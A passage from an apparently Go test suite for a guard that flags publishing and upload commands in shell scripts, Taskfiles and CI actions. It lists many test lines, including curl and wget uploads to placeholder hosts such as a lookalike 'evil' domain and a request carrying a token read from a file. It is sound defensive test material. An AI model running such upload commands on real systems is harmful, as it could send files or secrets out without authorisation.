		{"task --taskfile=FILE", "task --taskfile=x/ci.yml build\n", "task-taskfile"},
		{"task -t remote", "task -t https://example.invalid/Taskfile.yml build\n", "task-taskfile"},
		{"go run task -t", "go run github.com/go-task/task/v3/cmd/task@v3.55.0 -t ci.yml build\n", "task-taskfile"},
		{"task -t substituted directory", "task -t \"$(mktemp -d)/Taskfile.yml\"\n", "task-taskfile"},
		{"task --taskfile= variable directory", "task --taskfile=\"$dir/Taskfile.yml\" build\n", "task-taskfile"},
		{"task -t default name passes", "task -t packaging/Taskfile.dist.yml build\ntask --taskfile=x/taskfile.yaml a\n", ""},
		{"task CLI_ARGS after -- pass", "task test -- -t x.yml\n", ""},
		{"task -d passes", "task -d \"$root\" --dry --verbose x\n", ""},
		{"curl cluster -fsST", "curl -fsST dist/x.tar.gz https://up.example.com/\n", "http-upload"},
		{"curl cluster -sd", "curl -sd @x https://up.example.com/\n", "http-upload"},
		{"curl cluster -fsSLF", "curl -fsSLF f=@x https://up.example.com/\n", "http-upload"},
		{"curl cluster -sXPOST", "curl -sXPOST https://up.example.com/\n", "http-upload"},
		{"curl cluster -sX POST", "curl -sX POST https://up.example.com/\n", "http-upload"},
		{"curl attached value holding a G", "curl -uGROUP:pw -d @f https://up.example.com/\n", "http-upload"},
		{"curl attached value holding upload letters passes", "curl -sHX-Trace:dF https://example.invalid/f\n", ""},
		{"curl --data-binary", "curl --data-binary @x https://up.example.com/\n", "http-upload"},
		{"curl cluster GET passes", "curl -fsSLG -d q=x https://example.invalid/\n", ""},
		{"curl cluster download passes", "curl -fsSL https://example.invalid/f -o f\n", ""},
		{"cr upload", "cr upload -o o -r r\n", "chart-publish"},
		{"cr index push", "cr index --push\n", "chart-publish"},
		{"cr package passes", "cr package chart/\n", ""},
		{"gh api POST releases", "gh api -X POST repos/o/r/releases\n", "gh-release"},
		{"gh api --method PUT", "gh api --method PUT repos/o/r/contents/x\n", "gh-release"},
		{"gh api --method=POST", "gh api --method=POST uploads.github.com/x\n", "gh-release"},
		{"gh api with field", "gh api repos/o/r/releases -f tag_name=v1\n", "gh-release"},
		{"gh api GET passes", "gh api repos/o/r/releases\n", ""},
		{"gh api attached -f", "gh api repos/o/r/releases -ftag_name=v1\n", "gh-release"},
		{"gh api attached -F", "gh api repos/o/r/releases -Fk=v\n", "gh-release"},
		{"gh api --field=", "gh api repos/o/r/releases --field=k=v\n", "gh-release"},
		{"gh api --raw-field=", "gh api repos/o/r/releases --raw-field=k=v\n", "gh-release"},
		{"gh api --input", "gh api repos/o/r/releases --input body.json\n", "gh-release"},
		{"gh api --input=", "gh api repos/o/r/releases --input=body.json\n", "gh-release"},
		{"gh api graphql query passes", "gh api graphql -f query='query { viewer { login } }'\n", ""},
		{"gh api graphql attached query passes", "gh api graphql -fquery='{ viewer { login } }'\n", ""},
		{"gh api graphql mutation", "gh api graphql -f query='mutation { deleteRef }'\n", "gh-release"},
		{"gh api graphql mutation in -F", "gh api graphql -F query='mutation { x }'\n", "gh-release"},
		{"gh api graphql query from file", "gh api graphql -F query=@q.graphql\n", "gh-release"},
		{"gh api graphql query from variable", "gh api graphql -f query=\"$Q\"\n", "gh-release"},
		{"gh api graphql --input", "gh api graphql --input q.json\n", "gh-release"},
		{"gh api graphql without query", "gh api graphql\n", "gh-release"},
		{"oras attach", "oras attach --artifact-type x r/i f\n", "registry-push"},
		{"regctl artifact put", "regctl artifact put r/i\n", "registry-push"},
		{"notation sign", "notation sign r/i@sha256:x\n", "registry-push"},
		{"skopeo copy", "skopeo copy dir:a docker://b\n", "registry-push"},
		{"oras push", "oras push r/x f\n", "registry-push"},
		{"crane push", "crane push a b\n", "registry-push"},
		{"regctl copy", "regctl image copy a b\n", "registry-push"},
		{"regctl image mod", "regctl image mod r/i:v1 --replace --to-oci\n", "registry-push"},
		{"regctl image import", "regctl image import r/i:v1 image.tar\n", "registry-push"},
		{"regctl index create", "regctl index create r/i:v1 --ref r/i:amd64\n", "registry-push"},
		{"oras manifest index create", "oras manifest index create r/i:v1 amd64 arm64\n", "registry-push"},
		{"regctl and oras reads pass", "regctl image inspect r/i:v1\noras manifest fetch r/i:v1\n", ""},
		{"ko build", "ko build ./cmd/x\n", "registry-push"},
		{"helm push", "helm push c.tgz oci://x\n", "helm-push"},
		{"helm cm-push", "helm cm-push c.tgz repo\n", "helm-push"},
		{"gh release", "gh release create v1\n", "gh-release"},
		{"git push", "git push origin v1\n", "git-push"},
		{"rekor-cli upload", "rekor-cli upload --artifact a\n", "rekor-upload"},
		{"npm publish", "npm publish\n", "package-publish"},
		{"yarn publish", "yarn publish\n", "package-publish"},
		{"pnpm publish", "pnpm publish\n", "package-publish"},
		{"cargo publish", "cargo publish\n", "package-publish"},
		{"gem push", "gem push x.gem\n", "package-publish"},
		{"nuget push", "nuget push x.nupkg\n", "package-publish"},
		{"twine upload", "twine upload dist/*\n", "package-publish"},
		{"curl upload-file", "curl --upload-file f https://x.invalid/f\n", "http-upload"},
		{"curl -T", "curl -T f https://x.invalid/f\n", "http-upload"},
		{"curl -X PUT", "curl -X PUT https://x.invalid/f\n", "http-upload"},
		{"curl -XPOST", "curl -XPOST https://x.invalid/f\n", "http-upload"},
		{"curl data", "curl -d @f https://x.invalid/f\n", "http-upload"},
		{"curl data no url", "curl -d @f \"$URL\"\n", "http-upload"},
		{"curl post to lookalike host", "curl -d x https://localhost.evil.invalid/\n", "http-upload"},
		{"curl --json", "curl --json @f https://x.invalid/f\n", "http-upload"},
		{"curl --form", "curl --form f=@x https://x.invalid/f\n", "http-upload"},
		{"curl --request PUT", "curl --request PUT https://x.invalid/f\n", "http-upload"},
		{"curl --request=POST", "curl --request=POST https://x.invalid/f\n", "http-upload"},
		{"curl --request GET passes", "curl --request GET https://x.invalid/f\n", ""},
		{"wget --method=PUT", "wget --method=PUT https://x.invalid/f\n", "http-upload"},
		{"wget post-file", "wget --post-file=f https://x.invalid/\n", "http-upload"},

		{"goreleaser snapshot passes", "goreleaser release --snapshot --clean\n", ""},
		{"goreleaser snapshot without a subcommand passes", "goreleaser --snapshot --clean\ngoreleaser --clean --snapshot\n", ""},
		{"goreleaser version and help pass", "goreleaser --version\ngoreleaser -v\ngoreleaser --help\ngoreleaser -h\n", ""},
		{"goreleaser check passes", "goreleaser check\n", ""},
		{"goreleaser unseen args pass", "goreleaser \"${args[@]}\"\n", ""},
		{"go install goreleaser passes", "go install github.com/goreleaser/goreleaser/v2@v2.20.6\n", ""},
		{"package list in loop passes", "for p in github.com/sigstore/cosign/v3/cmd/cosign@v3 helm.sh/helm/v4/cmd/helm@v4; do go install \"$p\"; done\n", ""},
		{"cosign keygen and verify pass", "cosign generate-key-pair\ncosign verify-blob --key k --bundle b f\n", ""},
		{"syft attest", "syft attest --key k.key registry.invalid/vx-muro:snap\n", "syft-subcommand"},
		{"syft attest after a flag value", "syft -o spdx-json attest registry.invalid/vx-muro:snap\n", "syft-subcommand"},
		{"go run syft attest", "go run github.com/anchore/syft/cmd/syft@v1.58.0 attest img\n", "syft-subcommand"},
		{"syft login", "syft login registry.invalid -u u\n", "syft-subcommand"},
		{"syft convert", "syft convert s.json -o cyclonedx-json\n", "syft-subcommand"},
		{"syft source scan passes", "syft \"$artifact\" --output \"spdx-json=$document\"\n", ""},
		{"syft scan passes", "syft scan dir:. -o spdx-json=sbom.json\n", ""},
		{"syft publish", "syft publish registry.invalid/vx-muro:snap\n", "syft-subcommand"},
		{"syft scan, two sources", "syft scan dir:. registry.invalid/x\n", "syft-subcommand"},
		{"syft scan, other flag", "syft scan dir:. -o spdx-json=s.json --enrich all\n", "syft-subcommand"},
		{"syft scan, config file", "syft scan -c syft.yaml dir:.\n", "syft-subcommand"},
		{"syft scan, attached output flag", "syft scan dir:. --output=spdx-json=s.json\n", "syft-subcommand"},
		{"syft scan, no source", "syft scan -o spdx-json\n", "syft-subcommand"},
		{"syft alone", "syft\n", "syft-subcommand"},
		{"syft scan with redirects passes", "syft scan \"docker-archive:dist/$tar\" -o \"spdx-json=dist/$tar.sbom.json\" >\"$rel/syft.log\" 2>&1 ||\n", ""},
		{"syft scan, redirect to a separate word passes", "syft dir:. -o spdx-json=s.json > log\n", ""},
		{"bash -c git push", "bash -c 'git push origin HEAD'\n", "git-push"},
		{"buildah commit to a registry", "buildah commit ctr docker://registry.invalid/vx-muro:snap\n", "docker-push"},
		{"buildah commit, flags first", "buildah commit --squash ctr docker://registry.invalid/x\n", "docker-push"},
		{"buildah commit local passes", "buildah commit ctr localhost/vx-muro:snap\nbuildah from docker://registry.invalid/base\n", ""},
		{"gh gist create", "gh gist create --public dist/checksums.txt\n", "gh-gist"},
		{"gh gist new", "gh gist new dist/x\n", "gh-gist"},
		{"gh gist edit", "gh gist edit 123 -a dist/x\n", "gh-gist"},
		{"gh gist view passes", "gh gist view 123\ngh gist list\n", ""},
		{"offline sign-blob passes", "cosign sign-blob --key env://K --signing-config=packaging/cosign/offline-signing-config.json --bundle b f --yes\n", ""},
		{"commented publish passes", "# docker push x\n  # helm push y\ntrue\n", ""},
		{"curl loopback post passes", "curl -s -X POST http://127.0.0.1:8080/x\n", ""},
		{"curl localhost data passes", "curl -d x https://localhost:8443/x\n", ""},
		{"curl GET with -G data passes", "curl -G --data-urlencode q=x https://example.invalid/\n", ""},
		{"curl GET with --get data passes", "curl --get --data q=x https://example.invalid/\n", ""},
		{"curl IPv6 loopback post passes", "curl -X POST http://[::1]:8080/x\n", ""},
		{"curl download passes", "curl -fsSL https://example.invalid/f -o f\n", ""},
		{"docker run passes", "docker run --rm img push-not\npodman build -t x .\n", ""},

		// A tool run from its image is that tool, whatever the tag.
		{"cosign from a tagged image", "podman run --rm gcr.io/projectsigstore/cosign:v3.1.7 sign img\n", "cosign-tlog"},
		{"cosign from a tagged image with a digest", "podman run --rm gcr.io/projectsigstore/cosign:v3.1.7@sha256:0a1b sign img\n", "cosign-tlog"},
		{"cosign from a registry with a port", "docker run --rm localhost:5000/cosign:v1 sign img\n", "cosign-tlog"},
		{"crane from a tagged image", "docker run --rm -v \"$PWD:/w\" -w /w gcr.io/go-containerregistry/crane:v0.21.6 copy a b\n", "registry-push"},
		{"oras from an image in variables", "\"$ENGINE\" run --rm \"$REG/oras:${ORAS_VERSION:-v1.5.0}\" push r/x f\n", "registry-push"},
		{"crane from an image tagged by a substitution", "docker run --rm \"r/crane:$(cat v)\" copy a b\n", "registry-push"},
		{"shell from a tagged image", "docker run --rm r/bash:5 -c 'docker build --label \"a;b\" --push .'\n", "docker-push"},
		{"cosign verify from a tagged image passes", "podman run --rm gcr.io/projectsigstore/cosign:v3.1.7 verify --key k img\n", ""},
		{"tool name before a colon in a message passes", "echo \"cosign: not installed\"\necho \"git: push failed\"\n", ""},
		{"tool name as a host passes", "curl -fsS http://syft:8080\nnc -z cosign:443\n", ""},
		{"tool name in a flag value of docker run passes", "docker run --add-host syft:127.0.0.1 -u cosign:cosign img\n", ""},
		{"tool name in a mount passes", "podman run --rm -v tools:/usr/bin/syft:ro img\n", ""},
		{"npm script named after a tool passes", "npm run cosign:keys\n", ""},
		{"npm script with a variable in an option passes", "npm --prefix \"$ROOT\" run cosign:keys\nnpm run --prefix \"$ROOT\" syft:scan\n", ""},
		{"npm script after an assignment or a keyword passes", "CI=\"$CI\" npm run cosign:keys\nif [ -n \"$X\" ]; then npm run syft:scan; fi\n{ npm run syft:scan; }\n", ""},
		{"npm script in a template branch passes", "{{if .X}} npm run cosign:keys {{end}}\n", ""},
		{"oras, engine in a template", "{{.ENGINE}} run --rm r/oras:v1 push r/x f\n", "registry-push"},
		{"oras, engine in a variable after wrappers", "if ! DEBUG=1 sudo -E env A=b timeout 60 \"$ENGINE\" run --rm r/oras:v1 push r/x f; then exit 1; fi\n", "registry-push"},
		{"oras, engine in a variable with options", "\"$ENGINE\" --log-level debug run --rm r/oras:v1 push r/x f\n", "registry-push"},
		{"oras, engine in a variable in a branch", "{{if .X}}\"$ENGINE\" run --rm r/oras:v1 push r/x f{{end}}\n", "registry-push"},
		{"address in the container's arguments passes", "docker run --rm curlimages/curl -fsS syft:8080\n", ""},
		{"address in the arguments after clustered and = options passes", "podman run -it --pull=never curlimages/curl -fsS syft:8080\n", ""},
		{"npm script run in a container passes", "docker run --rm node npm run cosign:keys\n", ""},
		{"cosign after options with and without a value", "docker run -it --name run --init --pull=never -e A=b r/cosign:v3 sign img\n", "cosign-tlog"},
		{"cosign after an option the guard does not know", "podman run --no-hosts r/cosign:v3 sign img\n", "cosign-tlog"},
		{"cosign after flags in a variable", "docker run --rm $FLAGS r/cosign:v3 sign img\n", "cosign-tlog"},
		{"cosign after flags in a template", "docker run --rm {{.DOCKER_FLAGS}} r/cosign:v3 sign img\n", "cosign-tlog"},
		{"oras after flags in an array", "docker run --rm \"${args[@]}\" r/oras:v1 push r/x f\n", "docker-push,registry-push"},
		{"cosign after flags from a substitution", "docker run --rm $(cat flags) r/cosign:v3 sign img\n", "cosign-tlog"},
		{"oras, engine in a variable after xargs", "xargs -n 1 \"$ENGINE\" run --rm r/oras:v1 push r/x <list\n", "registry-push"},
		{"volume named after a tool passes", "docker run --rm -v cosign:$DIR img\ndocker run --volume cosign:$DIR img\n", ""},
		{"volumes from a container named after a tool pass", "docker run --rm --volumes-from cosign:ro img\n", ""},
		{"cosign after a volume named after a tool", "docker run --rm -v cosign:$DIR r/cosign:v3 sign img\n", "cosign-tlog"},
		{"tagged image pulled passes", "docker pull anchore/syft:v1.58.0\n", ""},

		// A substitution or a redirection is part of the command around it.
		{"flag after a substitution", "docker buildx build -t \"r/app:$(git describe)\" --push .\n", "docker-push"},
		{"flag after a backtick substitution", "docker buildx build -t r/app:`git describe` --push .\n", "docker-push"},
		{"flag after a process substitution", "docker buildx build --secret id=x,src=<(cat t) --push .\n", "docker-push"},
		{"flag after nested substitutions", "docker buildx build -t \"r/app:$(basename \"$(git describe)\")\" --push .\n", "docker-push"},
		{"flag after nested backticks", "docker buildx build -t r/app:`basename \\`git describe\\`` --push .\n", "docker-push"},
		{"flag after an arithmetic expansion", "docker buildx build -t r/app:$((n + 1)) --push .\n", "docker-push"},
		{"flag after a substitution over lines", "docker buildx build -t \"r/app:$(\n  git describe # a ) b\n)\" --push .\n", "docker-push"},
		{"flag after a quoted parenthesis", "docker buildx build -t \"r/app:$(tr -d ')\" ' <v)\" --push .\n", "docker-push"},
		{"flag after a substitution in sh -c", "bash -c 'docker buildx build -t \"r/app:$(git describe)\" --push .'\n", "docker-push"},
		{"flag after an escaped substitution in sh -c", "bash -c \"docker buildx build -t r/app:\\$(git describe) --push .\"\n", "docker-push"},
		{"git -C substitution push", "git -C \"$(git rev-parse --show-toplevel)\" push origin HEAD\n", "git-push"},
		{"curl header substitution upload", "curl -H \"Authorization: Bearer $(cat t)\" -T dist/x.rpm https://host.invalid/\n", "http-upload"},
		{"curl url from a substitution", "curl -T f \"https://$(cat host)/\"\n", "http-upload"},
		{"graphql query from a substitution", "gh api graphql -f query=\"$(cat q)\"\n", "gh-release"},
		{"publish inside a substitution", "out=$(docker push x)\n", "docker-push"},
		{"publish inside a nested substitution", "echo \"$(echo \"$(docker push x)\")\"\n", "docker-push"},
		{"publish inside a backtick substitution", "out=`docker push x`\n", "docker-push"},
		{"publish on a later line of a substitution", "out=$(\n  # note\n  docker push x\n)\n", "docker-push"},
		{"publish after an unclosed substitution", "grep '$(' f 'x # y'; docker push x\n", "docker-push"},
		{"publish after a lone backtick", "echo 'a`b'; docker push x\n", "docker-push"},
		{"flag after 2>&1", "docker buildx build . 2>&1 --push\n", "docker-push"},
		{"flag after &>", "docker buildx build . &>log --push\n", "docker-push"},
		{"&> attached to the subcommand", "git push&>log\n", "git-push"},
		{"unclosed substitution attached to the subcommand", "echo 'git push$('\n", "git-push"},
		{"flag after >|", "docker buildx build . >|log --push\n", "docker-push"},
		{"publish after a background command", "sleep 1 & docker push x\n", "docker-push"},
		{"publish after a redirected command", "true 2>&1 && docker push x\n", "docker-push"},
		// A separator inside quotes is text to the shell.
		{"flag after a quoted semicolon", "docker build --label \"a;b\" --push .\n", "docker-push"},
		{"flag after quoted parentheses", "docker build --label \"foo (bar)\" --push .\n", "docker-push"},
		{"flag after a quoted pipe", "docker build --label 'a|b' --push .\n", "docker-push"},
		{"flag after a quoted ampersand", "docker build --label \"a & b\" --push .\n", "docker-push"},
		{"flag after an escaped semicolon", "docker build --label a\\;b --push .\n", "docker-push"},
		{"flag after a quoted semicolon in sh -c", "bash -c 'docker build --label \"a;b\" --push .'\n", "docker-push"},
		{"flag after an escaped quote in sh -c", "bash -c \"docker build --label \\\"a;b\\\" --push .\"\n", "docker-push"},
		{"flag after a quoted semicolon in sh -c over lines", "bash -c '\n  # note\n  docker build --label \"a;b\" --push .\n'\n", "docker-push"},
		{"continued sh -c line", "bash -c \"docker build --label 'a;b' \\\n  --push .\"\n", "docker-push"},
		{"curl url with a query, -T", "curl \"https://h.invalid/x?a=1&b=2\" -T f\n", "http-upload"},
		{"curl url with a query, -d", "curl \"https://h.invalid/x?a=1&b=2\" -d @f\n", "http-upload"},
		{"curl header with a semicolon", "curl -H \"Accept: a;q=1\" -T f https://h.invalid/\n", "http-upload"},
		{"publish in a second command of sh -c", "sh -c 'a; docker push x'\n", "docker-push"},
		{"flag after a template pipeline", "docker build -t {{.IMG | default \"x\"}} --push .\n", "docker-push"},
		{"flag after a quoted template pipeline", "docker build -t \"{{.IMG | default \"x y\"}}\" --push .\n", "docker-push"},
		{"publish after an unclosed template", "echo '{{'; docker push x\n", "docker-push"},
		{"curl loopback post with a query passes", "curl -d x \"http://localhost:8080/?a=1&b=2\"\n", ""},
		{"curl download with a query passes", "curl -fsSL \"https://h.invalid/x?a=1&T=2\" -o f\n", ""},
		{"push as a word of a quoted script passes", "docker run img sh -c \"echo a; echo push\"\n", ""},
		{"push as a word of a quoted label passes", "docker build --label \"a; push\" .\n", ""},
		{"quoted semicolon before another command passes", "docker build --label \"a;b\" . ; echo --push\n", ""},
		{"template pipeline passes", "docker build -t {{.IMG | default \"push\"}} . && echo ok\n", ""},

		// A redirection ends the word before it.
		{"redirection attached to git push", "git push>log\n", "git-push"},
		{"redirection attached to git push, /dev/null", "git push>/dev/null 2>&1\n", "git-push"},
		{"redirection attached to docker push", "docker push>log x\n", "docker-push"},
		{"redirection attached to gh release", "gh release>log\n", "gh-release"},
		{"input redirection attached to git push", "git push<in\n", "git-push"},
		{"redirection attached in a quoted-label command", "docker --label \"a;b\" push>log\n", "docker-push"},
		{"syft scan with an attached redirection passes", "syft dir:. -o spdx-json=s.json>log 2>>err\n", ""},

		{"flag after escaped backticks in sh -c", "bash -c \"docker build -t \\`git describe\\` --push .\"\n", "docker-push"},
		{"flag after escaped backticks for another shell", "ssh h \"docker build -t \\`git describe\\` --push .\"\n", "docker-push"},
		{"publish inside escaped backticks", "ssh h \"echo \\`docker push x\\`\"\n", "docker-push"},
		{"escaped backticks in prose pass", "echo \"run \\`task lint\\` first\"\n", ""},
		{"flag after a quoted case substitution", "docker build -t \"r:$(case $x in a) echo 1;; esac)\" --push .\n", "docker-push"},
		{"flag after a bare case substitution", "docker build -t $(case $x in a) echo 1;; *) echo 2;; esac) --push .\n", "docker-push"},
		{"flag after case as an argument", "docker build -t $(grep case f) --push .\n", "docker-push"},
		{"flag after a heredoc apostrophe", "docker build --label \"$(cat <<EOF\nit's\nEOF\n)\" --push .\n", "docker-push"},
		{"flag after a heredoc apostrophe closed later", "docker build --label \"$(cat <<'EOF'\nit's\nEOF\n)\" --push .\necho 'x' \"$(date)\"\n", "docker-push"},
		{"flag after a heredoc apostrophe, case later", "docker build --label \"$(cat <<EOF\nit's\nEOF\n)\" --push .\necho it\\'s 'x'\"'\"\ncase $1 in a) echo 1;; esac\n", "docker-push"},
		{"flag after a nested case substitution", "docker build -t $(case $x in (a) case $y in b) echo 1;; esac;; c) echo 2;; esac) --push .\n", "docker-push"},
		{"publish in a case inside a substitution", "x=$(case $x in a) docker push x;; esac)\n", "docker-push"},
		{"publish after a heredoc in a substitution", "x=$(cat <<-EOF\n\tit's (\n\tEOF\n)\ndocker push x\n", "docker-push"},
		{"flag after a case over lines", "docker build -t $(case $x\nin a) echo 1;; esac) --push .\n", "docker-push"},
		{"flag after a hyphenated heredoc", "docker build --label $(cat <<'E-F'\nit's (\nE-F\n) --push .\n", "docker-push"},
		{"flag after a quoted semicolon after a heredoc apostrophe", "cat <<EOF\nit's\nEOF\ndocker build --label \"a;b\" --push .\n", "docker-push"},
		{"flag after escaped backticks after a heredoc in a substitution", "echo \"$(cat <<'E-F'\nit's (\nE-F\ndocker \\`true\\` push x\n)\"\n", "docker-push"},
		{"publish inside a heredoc", "bash <<EOF\ndocker push x\nEOF\n", "docker-push"},
		{"flag after a substitution inside a heredoc", "bash <<EOF\ndocker build -t \"r/app:$(git describe)\" --push .\nEOF\n", "docker-push"},

		{"flag after a case, quoted by a heredoc apostrophe", "cat <<EOF\nit's\nEOF\necho \\`# ; docker build -o $(case $x in a) echo 1;; esac) type=registry .\\`\n", "docker-push"},

		// Newer passes add to the scan of the line as written, never take from it.
		{"publish after literal backticks", "echo \\`# ; docker push x \\`\n", "docker-push"},
		{"subcommand attached to escaped backticks in sh -c", "bash -c \"git push\\`true\\`\"\n", "git-push"},
		{"subcommand attached to escaped backticks", "\"git push\\`true\\`\"\n", "git-push"},
		{"subcommand attached to a substitution", "git push$(true)\n", "git-push"},
		{"subcommand attached to a substitution with output", "docker push$(echo) x\n", "docker-push"},
		{"subcommand attached to a backtick substitution", "git push`true`\n", "git-push"},
		// Accepted false positives: the line as written is split at a
		// substitution and keeps an attached redirection, and that scan is never overruled.
		{"curl loopback post, substituted port and body", "curl -d \"$(cat b)\" \"http://localhost:$(cat port)/x\"\n", "http-upload"},
		{"offline sign-blob, substituted key", "cosign sign-blob --key \"$(cat k)\" --signing-config=packaging/cosign/offline-signing-config.json f\n", "cosign-tlog"},
		{"offline sign-blob with an attached redirection", "cosign sign-blob --key k --signing-config=packaging/cosign/offline-signing-config.json>log f\n", "cosign-tlog"},
		{"substitution in another command passes", "docker build -t \"r/app:$(git describe)\" . && echo --push\n", ""},
		{"push as an argument of the inner command passes", "docker run img \"$(echo push)\"\n", ""},
		{"2>&1 passes", "docker build . >log 2>&1\ngit fetch origin 2>&1 | tee push\n", ""},
		{"syft scan with &> and >| passes", "syft dir:. -o spdx-json=s.json &>log\nsyft dir:. -o spdx-json=s.json >|log\nsyft dir:. -o spdx-json=s.json &>> log\n", ""},
	}
	runCases("x.sh", cases, func(p string) []violation { return CheckScripts(filepath.Dir(p)) })

	// The scan of a line as written may not be weakened by any later reading of
	// it, whatever the line is wrapped in.
	It("refuses whatever the scan as written refuses", func() {
		wrappers := []string{
			"%s", "true; %s", "x=$(%s)", "x=`%s`", "echo \"$(%s)\"", "bash -c '%s'", "bash -c \"%s\"", "echo \\`%s\\`",
			"echo \\`# ; %s \\`", "%s$(true)", "%s`true`", "%s\\`true\\`", "$(echo case a in b) %s; y=$(date)",
			"case $x in a) %s;; esac", "cat <<EOF\nit's\nEOF\n%s", "{{if .X}}%s{{end}}", "{{.X | default \"%s\"}}",
			"# %s", "%s >log 2>&1", "echo '$(' \"%s\" ')'",
		}
		refused := 0
		check := func(line string) {
			written, all := checker{}, checker{}
			written.scriptAsWritten(line, 1)
			all.script(line, 1)
			if len(written.vs) > 0 {
				refused++
			}
			Expect(rulesOf(all.vs)).To(ContainElements(rulesOf(written.vs)), line)
		}
		// Every row in every wrapper, and the first row of each rule in every
		// pair of them.
		paired := map[string]bool{}
		for _, tc := range cases {
			for _, inner := range wrappers {
				line := strings.ReplaceAll(inner, "%s", strings.TrimSuffix(tc.body.(string), "\n"))
				check(line + "\n")
				if paired[tc.rule] {
					continue
				}
				for _, outer := range wrappers {
					check(strings.ReplaceAll(outer, "%s", line) + "\n")
				}
			}
			paired[tc.rule] = true
		}
		Expect(refused).To(BeNumerically(">", len(cases)), "the corpus holds too few refused lines")
	})
})

var _ = Describe("ScriptsAndActionsDirs", func() {
	It("passes an absent scripts dir", func() {
		Expect(CheckScripts(filepath.Join(GinkgoT().TempDir(), "absent"))).To(BeEmpty())
	})
	runCases("x.py", []tcase{{"other interpreter", "import os\n", "unscanned-script"}},
		func(p string) []violation { return CheckScripts(filepath.Dir(p)) })

	act := func(body string) string {
		return "name: a\nruns:\n  using: composite\n  steps:\n" + body
	}
	runCases(".github/actions/x/action.yml", []tcase{
		{"clean composite", act("    - run: task lint\n      shell: bash\n"), ""},
		{"composite docker push", act("    - run: docker push x\n      shell: bash\n"), "docker-push"},
		{"composite other action", act("    - uses: docker/login-action@v3\n"), "action-not-allowed"},
		{"node action", "name: a\nruns:\n  using: node20\n  main: x.js\n", "action-not-allowed"},
		{"docker action", "name: a\nruns:\n  using: docker\n  image: Dockerfile\n", "action-not-allowed"},
	}, func(p string) []violation { return CheckActions(filepath.Join(filepath.Dir(p), "..", "..")) })
	runCases(".github/actions/x/action.yaml", []tcase{
		{"composite docker push, action.yaml", act("    - run: docker push x\n      shell: bash\n"), "docker-push"},
	}, func(p string) []violation { return CheckActions(filepath.Join(filepath.Dir(p), "..", "..")) })
})

var _ = Describe("Taskfile", func() {
	runCases("Taskfile.yml", []tcase{
		{"clean", "version: '3'\ntasks:\n  a:\n    desc: never docker push\n    cmd: go test ./...\n", ""},
		{"cmd", "version: '3'\ntasks:\n  a:\n    cmd: docker push x\n", "docker-push"},
		{"cmds list", "version: '3'\ntasks:\n  a:\n    cmds:\n      - go vet\n      - helm push a b\n", "helm-push"},
		{"flag after a template with parentheses", "version: '3'\ntasks:\n  a:\n    cmd: docker build -t {{(index .A 0)}} --push .\n", "docker-push"},
		{"flag after a template pipeline", "version: '3'\ntasks:\n  a:\n    cmd: docker build -t {{.IMG | default \"x\"}} --push .\n", "docker-push"},
		{"cmds map", "version: '3'\ntasks:\n  a:\n    cmds:\n      - cmd: gh release create v1\n", "gh-release"},
		{"defer", "version: '3'\ntasks:\n  a:\n    cmds:\n      - defer: git push\n", "git-push"},
		{"vars sh", "version: '3'\ntasks:\n  a:\n    vars:\n      V:\n        sh: curl -T f https://x.invalid\n    cmd: echo\n", "http-upload"},
		{"status", "version: '3'\ntasks:\n  a:\n    status:\n      - oras push a b\n    cmd: echo\n", "registry-push"},
		{"block scalar", "version: '3'\ntasks:\n  a:\n    cmd: |\n      set -e\n      goreleaser release --clean\n", "goreleaser-release"},
		// A template control action puts no text in the command; a value does.
		{"command after if", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{if .X}}docker push x{{end}}\n", "docker-push"},
		{"command after if, trimmed", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{- if .X -}}docker push x{{- end -}}\n", "docker-push"},
		{"subcommand before end", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{if .X}}git push{{end}}\n", "git-push"},
		{"command after else", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{if .X}}true{{else}}docker push x{{end}}\n", "docker-push"},
		{"command after else if", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{if .X}}true{{else if eq .Y \"a}}b\"}}docker push x{{end}}\n", "docker-push"},
		{"command before else", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{if .X}}git push{{else}}true{{end}}\n", "git-push"},
		{"command inside range", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{range .IMGS}}docker push {{.}};{{end}}\n", "docker-push"},
		{"command inside range over a pipeline", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{range $i, $t := splitList \" \" .T}}docker push {{$t}}\n      {{end}}\n", "docker-push"},
		{"command inside with", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{with .X}}docker push {{.}}{{end}}\n", "docker-push"},
		{"command inside block", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{block \"b\" .}}git push{{end}}\n", "git-push"},
		{"command inside define", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{define \"d\"}}git push{{end}}{{template \"d\"}}\n", "git-push"},
		{"command after a template comment", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{/* it's {{ */}}git push{{/* x */}}\n", "git-push"},
		{"command after a template assignment", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{$t := .T}}git push{{$t = \"x\"}}\n", "git-push"},
		{"flag in a conditional", "version: '3'\ntasks:\n  a:\n    cmd: |\n      docker build {{if .P}}--push{{end}} .\n", "docker-push"},
		{"flag in an else", "version: '3'\ntasks:\n  a:\n    cmd: |\n      docker build {{if .P}}--load{{else}}--push{{end}} .\n", "docker-push"},
		{"flag in a conditional attached to the word before", "version: '3'\ntasks:\n  a:\n    cmd: |\n      docker buildx build{{if .P}} --push{{end}} .\n", "docker-push"},
		{"subcommand in a conditional", "version: '3'\ntasks:\n  a:\n    cmd: |\n      docker {{if .P}}push{{else}}save{{end}} x\n", "docker-push"},
		{"flag on a line a trim marker joins", "version: '3'\ntasks:\n  a:\n    cmd: |\n      docker build .\n      {{- if .P}} -o type=registry{{end}}\n", "docker-push"},
		{"snapshot only in a conditional", "version: '3'\ntasks:\n  a:\n    cmd: |\n      goreleaser release --clean {{if .S}}--snapshot{{end}}\n", "goreleaser-release"},
		{"conditional tag passes", "version: '3'\ntasks:\n  a:\n    cmd: |\n      docker build {{if .T}}-t {{.T}}{{end}} .\n", ""},
		{"conditional environment passes", "version: '3'\ntasks:\n  a:\n    cmd: |\n      GOFIPS140={{if eq .FIPS \"1\"}}{{.M}} GODEBUG=fips140=only{{else}}off{{end}} go test ./...\n", ""},
		{"conditional lines pass", "version: '3'\ntasks:\n  a:\n    cmd: |\n      {{- if .X}}\n      docker build .\n      {{- end}}\n      echo --push\n", ""},
